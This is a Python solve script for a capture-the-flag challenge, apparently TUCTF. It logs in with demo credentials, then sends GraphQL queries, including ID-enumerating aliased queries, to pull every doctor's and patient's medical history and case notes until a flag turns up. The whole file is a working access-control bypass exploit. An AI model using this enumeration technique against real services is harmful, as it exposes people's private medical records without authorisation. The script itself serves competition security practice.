import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def get_base_url():
    for key in ("CTF_TARGET_URL", "TARGET_URL"):
        val = os.environ.get(key, "").strip()
        if val:
            return val.rstrip("/")
    host = os.environ.get("CTF_HOST", "").strip()
    port = os.environ.get("CTF_PORT", "").strip()
    if host:
        if host.startswith(("http://", "https://")):
            base = host.rstrip("/")
            if port and ":" not in base.split("://", 1)[1]:
                return f"{base}:{port}"
            return base
        scheme = "https" if (port == "443" or (not port and host.endswith(".tuctf.com"))) else "http"
        if port and port not in ("80", "443"):
            return f"{scheme}://{host}:{port}"
        return f"{scheme}://{host}"
    return ""


def find_flag(obj, pattern):
    if isinstance(obj, str):
        m = pattern.search(obj)
        return m.group(0) if m else None
    if isinstance(obj, list):
        for item in obj:
            found = find_flag(item, pattern)
            if found:
                return found
    elif isinstance(obj, dict):
        for val in obj.values():
            found = find_flag(val, pattern)
            if found:
                return found
    return None


def post_graphql(opener, base_url, query):
    payload = json.dumps({"query": query}).encode("utf-8")
    req = urllib.request.Request(
        f"{base_url}/graphql",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with opener.open(req, timeout=15) as resp:
            return json.loads(resp.read().decode("utf-8", errors="replace"))
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace")
        try:
            return json.loads(body)
        except json.JSONDecodeError:
            return {"error": f"HTTP {exc.code}", "body": body}


def build_aliased_query(field_name, ids, selection):
    parts = [f"{field_name[0]}{i}: {field_name}(id: {i}) {{ {selection} }}" for i in ids]
    return "{ " + " ".join(parts) + " }"


def main():
    base_url = get_base_url()
    if not base_url:
        sys.stderr.write("No target URL configured (CTF_TARGET_URL/TARGET_URL/CTF_HOST).\n")
        return 1

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    login_data = urllib.parse.urlencode({"username": "Demo", "password": "TUCTF"}).encode("utf-8")
    login_req = urllib.request.Request(
        f"{base_url}/",
        data=login_data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with opener.open(login_req, timeout=15) as resp:
        resp.read()

    patient_fields = "id name age medicalHistory caseNotes"
    queries = [
        "{ userData { id name age medicalHistory referrals { id reason specialist { id name department patients { " + patient_fields + " } } } } }",
        "{ allDoctors { id name department patients { " + patient_fields + " } } }",
        "{ allPatients { " + patient_fields + " } }",
        build_aliased_query("doctor", range(1, 21), f"id name department patients {{ {patient_fields} }}"),
        build_aliased_query("patient", list(range(1, 26)) + list(range(95, 116)), patient_fields),
    ]
    pattern = re.compile(r"TUCTF\{[^}]+\}")

    for q in queries:
        data = post_graphql(opener, base_url, q)
        flag = find_flag(data, pattern)
        if flag:
            print(flag)
            return 0

    sys.stderr.write("Flag not found in GraphQL responses.\n")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
